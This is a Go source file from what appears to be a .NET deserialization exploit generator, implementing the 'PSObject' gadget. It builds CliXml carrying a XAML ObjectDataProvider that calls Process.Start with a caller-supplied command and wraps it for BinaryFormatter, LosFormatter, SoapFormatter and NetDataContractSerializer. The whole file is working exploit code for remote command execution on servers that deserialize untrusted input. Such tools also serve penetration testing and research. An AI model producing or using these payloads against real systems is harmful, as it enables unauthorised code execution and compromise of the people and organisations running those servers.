package gadget

import (
	"fmt"

	"g0serial/internal/escape"
	"g0serial/internal/model"
	"g0serial/internal/nrbf"
	"g0serial/internal/spec"
)

func init() { Register(&PSObject{}) }

const psAssembly = "System.Management.Automation, Version=3.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35"

// clixml
type PSObject struct{}

func (*PSObject) Name() string { return "PSObject" }

func (*PSObject) SupportedFormatters() []string {
	return []string{
		spec.FormatterBinaryFormatter,
		spec.FormatterLosFormatter,
		spec.FormatterSoapFormatter,
		spec.FormatterNetDataContractSerializer,
	}
}

func (g *PSObject) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	clixml := buildCliXml(cmd)
	if opts.Minify {
		clixml = escape.MinifyXML(clixml)
	}

	switch formatter {
	case spec.FormatterBinaryFormatter, spec.FormatterLosFormatter:
		w := nrbf.NewRaw()
		w.Header()
		w.Library(2, psAssembly)
		w.ClassWithMembersAndTypes(1, "System.Management.Automation.PSObject",
			[]string{"CliXml"}, []byte{1}, [][]byte{nil}, 2)
		w.String(3, clixml)
		return w.Bytes(), nil

	case spec.FormatterSoapFormatter:
		body := fmt.Sprintf(`<a1:PSObject id="ref-1" xmlns:a1="http://schemas.microsoft.com/clr/nsassem/System.Management.Automation/System.Management.Automation%%2C%%20Version%%3D3.0.0.0%%2C%%20Culture%%3Dneutral%%2C%%20PublicKeyToken%%3D31bf3856ad364e35">
<CliXml id="ref-3">%s</CliXml>
</a1:PSObject>`, escape.XMLText(clixml))
		return renderRaw(fmt.Sprintf(soapEnvelope, body), opts, true), nil

	case spec.FormatterNetDataContractSerializer:
		t := `<root>
<a1:PSObject z:Type="System.Management.Automation.PSObject" z:Assembly="` + psAssembly + `" xmlns:z="http://schemas.microsoft.com/2003/10/Serialization/" xmlns="">
<CliXml>` + escape.XMLText(clixml) + `</CliXml>
</a1:PSObject>
</root>
`
		return renderRaw(t, opts, true), nil

	default:
		return nil, fmt.Errorf("PSObject does not support formatter %q", formatter)
	}
}

func buildCliXml(cmd spec.Command) string {
	cmdPart := "&lt;System:String&gt;" + escape.XMLText(cmd.FileName) + "&lt;/System:String&gt;"
	if cmd.HasArgs {
		cmdPart += "\n        &lt;System:String&gt;\"" + escape.XMLText(cmd.Arguments) + "\" &lt;/System:String&gt;"
	}
	return `
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">&#xD;
<Obj RefId="0">&#xD;
    <TN RefId="0">&#xD;
      <T>Microsoft.Management.Infrastructure.CimInstance#System.Management.Automation/RunspaceInvoke5</T>&#xD;
      <T>Microsoft.Management.Infrastructure.CimInstance#RunspaceInvoke5</T>&#xD;
      <T>Microsoft.Management.Infrastructure.CimInstance</T>&#xD;
      <T>System.Object</T>&#xD;
    </TN>&#xD;
    <ToString>RunspaceInvoke5</ToString>&#xD;
    <Obj RefId="1">&#xD;
      <TNRef RefId="0" />&#xD;
      <ToString>RunspaceInvoke5</ToString>&#xD;
      <Props>&#xD;
        <Nil N="PSComputerName" />&#xD;
		<Obj N="test1" RefId ="20" > &#xD;
          <TN RefId="1" > &#xD;
            <T>System.Windows.Markup.XamlReader[], PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35</T>&#xD;
            <T>System.Array</T>&#xD;
            <T>System.Object</T>&#xD;
          </TN>&#xD;
          <LST>&#xD;
            <S N="Hash" >  
		&lt;ResourceDictionary
  xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
  xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
  xmlns:System="clr-namespace:System;assembly=mscorlib"
  xmlns:Diag="clr-namespace:System.Diagnostics;assembly=system"&gt;
	 &lt;ObjectDataProvider x:Key="" ObjectType = "{ x:Type Diag:Process}" MethodName = "Start" &gt;
     &lt;ObjectDataProvider.MethodParameters&gt;
        ` + cmdPart + `
     &lt;/ObjectDataProvider.MethodParameters&gt;
    &lt;/ObjectDataProvider&gt;
&lt;/ResourceDictionary&gt;
			</S>&#xD;
          </LST>&#xD;
        </Obj>&#xD;
      </Props>&#xD;
      <MS>&#xD;
        <Obj N="__ClassMetadata" RefId ="2"> &#xD;
          <TN RefId="1" > &#xD;
            <T>System.Collections.ArrayList</T>&#xD;
            <T>System.Object</T>&#xD;
          </TN>&#xD;
          <LST>&#xD;
            <Obj RefId="3"> &#xD;
              <MS>&#xD;
                <S N="ClassName">RunspaceInvoke5</S>&#xD;
                <S N="Namespace">System.Management.Automation</S>&#xD;
                <Nil N="ServerName" />&#xD;
                <I32 N="Hash">460929192</I32>&#xD;
                <S N="MiXml"> &lt;CLASS NAME="RunspaceInvoke5" &gt;&lt;PROPERTY NAME="test1" TYPE ="string" &gt;&lt;/PROPERTY&gt;&lt;/CLASS&gt;</S>&#xD;
              </MS>&#xD;
            </Obj>&#xD;
          </LST>&#xD;
        </Obj>&#xD;
      </MS>&#xD;
    </Obj>&#xD;
    <MS>&#xD;
      <Ref N="__ClassMetadata" RefId ="2" />&#xD;
    </MS>&#xD;
  </Obj>&#xD;
</Objs>`
}
